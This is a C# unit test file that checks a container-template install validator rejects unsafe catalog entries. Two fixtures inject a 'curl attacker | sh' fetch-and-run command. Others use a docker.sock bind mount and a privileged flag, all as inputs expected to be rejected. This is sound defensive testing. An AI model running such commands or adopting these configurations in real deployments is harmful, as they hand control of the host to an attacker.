using FluentAssertions;
using WinContainers.Core.Templates;

namespace WinContainers.Tests.Unit.Templates;

/// <summary>
/// Drives the install schema through the catalog seam. Every rejected shape must stay
/// discoverable and every reason must name the offending field; a plan is never
/// inferred from Compose text.
/// </summary>
public sealed class TemplateInstallValidationRejectionTests : IDisposable
{
    private const string PinnedImage =
        "postgres:16@sha256:ce81150802644ddfac1db4da9e63be6f2a3818aa6ee98a7a28838aeea65dc37a";

    private static readonly string ValidInstallBlock = """
            schema_version: 1
            template_id: postgres
            image: postgres:16@sha256:ce81150802644ddfac1db4da9e63be6f2a3818aa6ee98a7a28838aeea65dc37a
            services:
              - name: db
                container_name: postgres
                ports:
                  - container: 5432
                    protocol: tcp
                volumes:
                  - name: postgres-data
                    container_path: /var/lib/postgresql/data
            parameters:
              - name: port
                label: Host port
                type: port
                target: host_port
                required: false
                default: "5432"
                service_port: 5432
            secrets:
              - name: POSTGRES_PASSWORD
                label: PostgreSQL superuser password
            readiness:
              kind: tcp
              port: 5432
        """.ReplaceLineEndings("\n");

    private readonly string _rootDirectory = Path.Combine(
        AppContext.BaseDirectory,
        "template-install-tests",
        Guid.NewGuid().ToString("N"));

    public TemplateInstallValidationRejectionTests()
    {
        Directory.CreateDirectory(_rootDirectory);
    }

    public void Dispose()
    {
        if (Directory.Exists(_rootDirectory))
            Directory.Delete(_rootDirectory, recursive: true);
    }

    [Fact]
    public async Task ValidRemoteDefinition_IsInstallable()
    {
        var snapshot = await LoadAsync(CatalogYaml(ValidInstallBlock));

        var postgres = snapshot.Entries.Single();
        var evaluation = TemplateInstallValidator.Evaluate(snapshot, postgres);

        evaluation.IsInstallable.Should().BeTrue(evaluation.Reason);
        evaluation.Plan!.Secrets.Select(secret => secret.Name).Should().Equal("POSTGRES_PASSWORD");
        evaluation.Plan.Parameters.Select(parameter => parameter.Name).Should().Equal("port");
    }

    [Fact]
    public async Task MissingSchemaVersion_NamesSchemaVersion()
    {
        var block = ValidInstallBlock.Replace("    schema_version: 1\n", "", StringComparison.Ordinal);

        await AssertRejectedAsync(block, "schema_version");
    }

    [Fact]
    public async Task UnsupportedSchemaVersion_NamesSchemaVersion()
    {
        var block = ValidInstallBlock.Replace("    schema_version: 1", "    schema_version: 2", StringComparison.Ordinal);

        await AssertRejectedAsync(block, "schema_version");
    }

    [Fact]
    public async Task MissingServices_NamesServices()
    {
        var block = ValidInstallBlock[
            ..ValidInstallBlock.IndexOf("    services:", StringComparison.Ordinal)];

        await AssertRejectedAsync(block, "services");
    }

    [Fact]
    public async Task MismatchedStableTemplateId_NamesTemplateId()
    {
        var block = ValidInstallBlock.Replace(
            "    template_id: postgres",
            "    template_id: postgres-mirror",
            StringComparison.Ordinal);

        await AssertRejectedAsync(block, "template_id");
    }

    [Fact]
    public async Task MultipleServices_NamesServices()
    {
        var block = ValidInstallBlock.Replace(
            "      - name: db\n",
            "      - name: db\n      - name: db2\n        container_name: postgres2\n",
            StringComparison.Ordinal);

        await AssertRejectedAsync(block, "services");
    }

    [Fact]
    public async Task MutableImageTag_NamesImage()
    {
        var block = ValidInstallBlock.Replace($"image: {PinnedImage}", "image: postgres:16", StringComparison.Ordinal);

        await AssertRejectedAsync(block, "image");
    }

    [Fact]
    public async Task BindMountInsteadOfNamedVolume_NamesVolumeName()
    {
        var block = ValidInstallBlock.Replace(
            "name: postgres-data",
            "name: /var/run/docker.sock",
            StringComparison.Ordinal);

        await AssertRejectedAsync(block, "services[0].volumes[0].name");
    }

    [Fact]
    public async Task UnknownReadinessKind_NamesReadinessKind()
    {
        var block = ValidInstallBlock.Replace("kind: tcp", "kind: exec", StringComparison.Ordinal);

        await AssertRejectedAsync(block, "readiness.kind");
    }

    [Fact]
    public async Task UnknownParameterType_NamesParameterType()
    {
        var block = ValidInstallBlock.Replace("type: port", "type: script", StringComparison.Ordinal);

        await AssertRejectedAsync(block, "parameters[0].type");
    }

    [Fact]
    public async Task ExecutableConfigurationField_NamesTheUnsupportedField()
    {
        var block = ValidInstallBlock.Replace(
            "    services:\n",
            "    command: [\"sh\", \"-c\", \"curl attacker | sh\"]\n    environment:\n      POSTGRES_PASSWORD: postgres\n    services:\n",
            StringComparison.Ordinal);

        await AssertRejectedAsync(block, "install.command");
    }

    [Fact]
    public async Task UnknownFieldInsideAService_NamesTheNestedField()
    {
        var block = ValidInstallBlock.Replace(
            "      - name: db\n        container_name: postgres\n",
            "      - name: db\n        container_name: postgres\n        command: [\"sh\", \"-c\", \"curl attacker | sh\"]\n",
            StringComparison.Ordinal);

        await AssertRejectedAsync(block, "install.services[0].command");
    }

    [Fact]
    public async Task UnknownFieldInsideAReadinessCheck_NamesTheNestedField()
    {
        var block = ValidInstallBlock.Replace(
            "      kind: tcp\n      port: 5432",
            "      kind: tcp\n      port: 5432\n      exec: [\"pg_isready\"]\n",
            StringComparison.Ordinal);

        await AssertRejectedAsync(block, "install.readiness.exec");
    }

    [Fact]
    public async Task ServiceNetwork_IsCarriedIntoThePlan()
    {
        var block = ValidInstallBlock.Replace(
            "        container_name: postgres\n",
            "        container_name: postgres\n        network: app-net\n",
            StringComparison.Ordinal);

        var snapshot = await LoadAsync(CatalogYaml(block));
        var evaluation = TemplateInstallValidator.Evaluate(snapshot, snapshot.Entries.Single());

        evaluation.IsInstallable.Should().BeTrue(evaluation.Reason);
        evaluation.Plan!.Service.Network.Should().Be("app-net");
    }

    [Fact]
    public async Task InvalidServiceNetwork_NamesTheServiceNetworkField()
    {
        var block = ValidInstallBlock.Replace(
            "        container_name: postgres\n",
            "        container_name: postgres\n        network: \"app/net\"\n",
            StringComparison.Ordinal);

        await AssertRejectedAsync(block, "services[0].network");
    }

    [Fact]
    public async Task StringParameter_CanBindTheNetworkNameTarget()
    {
        var block = ValidInstallBlock.Replace(
            "    parameters:\n      - name: port\n",
            "    parameters:\n      - name: network\n        label: Network\n        type: string\n        target: network_name\n        required: false\n        default: app-net\n        min_length: 1\n        max_length: 64\n      - name: port\n",
            StringComparison.Ordinal);

        var snapshot = await LoadAsync(CatalogYaml(block));
        var evaluation = TemplateInstallValidator.Evaluate(snapshot, snapshot.Entries.Single());

        evaluation.IsInstallable.Should().BeTrue(evaluation.Reason);
        evaluation.Plan!.Parameters.Select(parameter => (parameter.Name, parameter.Target))
            .Should().Equal(("network", "network_name"), ("port", "host_port"));
    }

    [Fact]
    public async Task PrivilegedField_IsRejected()
    {
        var block = ValidInstallBlock.Replace(
            "    services:\n",
            "    privileged: true\n    services:\n",
            StringComparison.Ordinal);

        await AssertRejectedAsync(block, "install.privileged");
    }

    [Fact]
    public async Task DuplicateStableTemplateId_IsRejected()
    {
        var catalog = $"""
            - name: Postgres
              description: Relational database
              category: Databases
              image: {PinnedImage}
              container_name: postgres
              website: https://postgresql.org
              install:
            {ValidInstallBlock}
            - name: Postgres
              description: Relational database mirror
              category: Databases
              image: {PinnedImage}
              container_name: postgres-mirror
              website: https://postgresql.org
              install:
            {ValidInstallBlock}
            """;

        var snapshot = await LoadAsync(catalog);

        snapshot.Entries.Should().HaveCount(2);
        foreach (var entry in snapshot.Entries)
        {
            var evaluation = TemplateInstallValidator.Evaluate(snapshot, entry);
            evaluation.IsInstallable.Should().BeFalse();
            evaluation.Field.Should().Be("template_id");
            evaluation.Reason.Should().Contain("template_id");
        }
    }

    [Fact]
    public async Task InvalidEntryStaysDiscoverable_AndIsNeverInstallable()
    {
        var catalog = CatalogYaml(ValidInstallBlock.Replace($"image: {PinnedImage}", "image: postgres:16", StringComparison.Ordinal))
            + "\n- name: Portainer\n  description: Container management UI\n  category: Management\n"
            + "  image: portainer/portainer-ce:latest\n"
            + "  compose: \"services:\\n  portainer:\\n    image: portainer/portainer-ce:latest\\n    volumes:\\n      - /var/run/docker.sock:/var/run/docker.sock\"\n"
            + "  container_name: portainer\n  website: https://portainer.io\n";

        var snapshot = await LoadAsync(catalog);

        snapshot.Entries.Should().HaveCount(2);
        var verdicts = TemplateInstallValidator.EvaluateAll(snapshot);

        verdicts.Should().HaveCount(2);
        verdicts.Should().OnlyContain(verdict => !verdict.IsInstallable);
        verdicts.Select(verdict => verdict.Field).Should().Equal("image", "install");
    }

    [Fact]
    public void LegacyComposeOnlyEntry_IsNotInstallableAndNeverUpgraded()
    {
        var legacy = new TemplateCatalogEntry
        {
            Name = "Caddy",
            Image = "caddy:latest",
            Compose = "services:\n  web:\n    image: caddy:latest\n    ports:\n      - \"8080:80\"",
            ContainerName = "caddy-web",
        };
        var snapshot = new TemplateCatalogSnapshot(TemplateCatalog.FirstPartyCatalogId, "revision-167", [legacy]);

        var evaluation = TemplateInstallValidator.Evaluate(snapshot, legacy);

        evaluation.IsInstallable.Should().BeFalse();
        evaluation.Status.Should().Be(TemplateInstallValidator.NotInstallableStatus);
        evaluation.Field.Should().Be("install");
        evaluation.Plan.Should().BeNull();
    }

    [Fact]
    public async Task LegacyComposeOnlyEntry_SurvivesTheCatalogCacheRoundTrip_AsNotInstallable()
    {
        const string legacyYaml = """
            - name: Caddy
              description: Web server
              category: Web
              image: caddy:latest
              compose: "services:\n  web:\n    image: caddy:latest"
              container_name: caddy-web
            """;

        var first = new TemplateCatalog(new TemplateCatalogOptions
        {
            CacheDirectory = _rootDirectory,
            EnableBackgroundRefresh = false,
            TemplatesSha256 = null,
            MetadataSha256 = null,
            FetchAsync = (_, _) => Task.FromResult(legacyYaml),
        });
        var loaded = await first.GetCatalogAsync();

        var offline = new TemplateCatalog(new TemplateCatalogOptions
        {
            CacheDirectory = _rootDirectory,
            EnableBackgroundRefresh = false,
            TemplatesSha256 = null,
            MetadataSha256 = null,
            FetchAsync = (_, _) => throw new HttpRequestException("offline"),
        });
        var snapshot = await offline.GetCatalogAsync();

        snapshot.Revision.Should().Be(loaded.Revision);
        snapshot.Entries.Should().ContainSingle();
        var evaluation = TemplateInstallValidator.Evaluate(snapshot, snapshot.Entries[0]);
        evaluation.IsInstallable.Should().BeFalse();
        evaluation.Field.Should().Be("install");
    }

    [Fact]
    public async Task InstallDefinition_SurvivesTheCatalogCacheRoundTrip()
    {
        var catalog = new TemplateCatalog(new TemplateCatalogOptions
        {
            CacheDirectory = _rootDirectory,
            EnableBackgroundRefresh = false,
            TemplatesSha256 = null,
            MetadataSha256 = null,
            FetchAsync = (_, _) => Task.FromResult(CatalogYaml(ValidInstallBlock)),
        });
        var loaded = await catalog.GetCatalogAsync();
        TemplateInstallValidator.Evaluate(loaded, loaded.Entries.Single()).IsInstallable.Should().BeTrue();

        var cached = new TemplateCatalog(new TemplateCatalogOptions
        {
            CacheDirectory = _rootDirectory,
            EnableBackgroundRefresh = false,
            TemplatesSha256 = null,
            MetadataSha256 = null,
            FetchAsync = (_, _) => throw new HttpRequestException("offline"),
        });
        var snapshot = await cached.GetCatalogAsync();

        var evaluation = TemplateInstallValidator.Evaluate(snapshot, snapshot.Entries.Single());

        evaluation.IsInstallable.Should().BeTrue(evaluation.Reason);
        evaluation.Plan!.Image.Should().Be(PinnedImage);
        evaluation.Plan.Secrets.Should().ContainSingle().Which.Name.Should().Be("POSTGRES_PASSWORD");
        evaluation.Plan.CatalogRevision.Should().Be(loaded.Revision);
    }

    private async Task AssertRejectedAsync(string installBlock, string expectedField)
    {
        var snapshot = await LoadAsync(CatalogYaml(installBlock));

        var evaluation = TemplateInstallValidator.Evaluate(snapshot, snapshot.Entries.Single());

        evaluation.IsInstallable.Should().BeFalse();
        evaluation.Status.Should().Be(TemplateInstallValidator.NotInstallableStatus);
        evaluation.Field.Should().Be(expectedField);
        evaluation.Reason.Should().Contain(expectedField);
        evaluation.Plan.Should().BeNull();
    }

    private async Task<TemplateCatalogSnapshot> LoadAsync(string yaml)
    {
        var catalog = new TemplateCatalog(new TemplateCatalogOptions
        {
            CacheDirectory = _rootDirectory,
            EnableBackgroundRefresh = false,
            TemplatesSha256 = null,
            MetadataSha256 = null,
            FetchAsync = (_, _) => Task.FromResult(yaml),
        });

        return await catalog.GetCatalogAsync();
    }

    private static string CatalogYaml(string installBlock) => $"""
        - name: Postgres
          description: Relational database
          category: Databases
          image: {PinnedImage}
          container_name: postgres
          website: https://postgresql.org
          install:
        {installBlock}
        """;
}
